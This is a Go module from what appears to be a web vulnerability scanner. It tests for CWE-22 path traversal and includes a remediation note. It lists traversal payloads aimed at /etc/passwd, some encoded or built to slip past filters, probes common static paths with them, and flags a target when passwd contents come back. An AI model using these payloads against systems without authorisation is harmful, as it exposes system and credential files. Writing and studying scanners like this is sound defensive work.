package automated

import (
	"fmt"
	"io"
	"net/url"
	"strings"

	"github.com/jshultz00/omniscan/internal/scanner"
)

func init() { scanner.Register(&pathTraversalModule{}) }

type pathTraversalModule struct{}

func (m *pathTraversalModule) ID() string                { return "CWE-22" }
func (m *pathTraversalModule) Name() string              { return "Improper Limitation of a Pathname (Path Traversal)" }
func (m *pathTraversalModule) OWASP() string             { return "A01 Broken Access Control" }
func (m *pathTraversalModule) Tier() scanner.Tier        { return scanner.TierAutomated }
func (m *pathTraversalModule) Severity() scanner.Severity { return scanner.SeverityHigh }
func (m *pathTraversalModule) Description() string {
	return "Path traversal allows an attacker to read files outside the intended directory by injecting relative path sequences (../) into file path parameters. On Unix systems this can expose /etc/passwd, application source code, private keys, and configuration files."
}
func (m *pathTraversalModule) Exploitation() string {
	return "Append /../../../etc/passwd or URL-encoded variants (%2e%2e%2f) to any parameter that names a file or directory. If the server resolves the path without stripping the traversal sequences, it returns the contents of arbitrary files on the filesystem."
}
func (m *pathTraversalModule) Remediation() string {
	return "Canonicalize file paths before use (filepath.Clean + filepath.EvalSymlinks in Go) and verify the result starts with the intended base directory. Never construct file paths from raw user input. Use allowlists of permitted filenames rather than blocklists of forbidden characters."
}

var traversalPayloads = []string{
	"../../../etc/passwd",
	"..%2F..%2F..%2Fetc%2Fpasswd",
	"%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
	"....//....//....//etc/passwd",
}

var traversalTargets = []string{
	"/static/", "/public/", "/avatar/", "/files/",
}

func (m *pathTraversalModule) Run(ctx *scanner.Context) (*scanner.Finding, error) {
	var evidence []scanner.Evidence
	vulnerable := false

	passwdMarkers := []string{"root:x:", "root:", "bin:x:", "daemon:x:", "/bin/bash", "/etc/shadow"}

	for _, base := range traversalTargets {
		for _, payload := range traversalPayloads {
			reqURL := ctx.Target + base + payload
			resp, err := ctx.Client.Get(reqURL)
			if err != nil {
				// Try URL-encoded version
				reqURL = ctx.Target + base + url.QueryEscape(payload)
				resp, err = ctx.Client.Get(reqURL)
				if err != nil {
					continue
				}
			}
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 16*1024))
			resp.Body.Close()

			bodyStr := string(body)
			for _, marker := range passwdMarkers {
				if strings.Contains(bodyStr, marker) {
					vulnerable = true
					evidence = append(evidence, scanner.Evidence{
						Label:    fmt.Sprintf("Path traversal: %s%s → /etc/passwd", base, payload),
						Request:  fmt.Sprintf("GET %s", reqURL),
						Response: fmt.Sprintf("HTTP %d — passwd content detected\n\n%s", resp.StatusCode, truncate(bodyStr, 500)),
						Note:     "Server returned /etc/passwd contents via path traversal.",
					})
					break
				}
			}
			if vulnerable {
				break
			}
		}
	}

	status := scanner.StatusNotDetected
	if vulnerable {
		status = scanner.StatusVulnerable
	}
	return &scanner.Finding{Status: status, Evidence: evidence}, nil
}
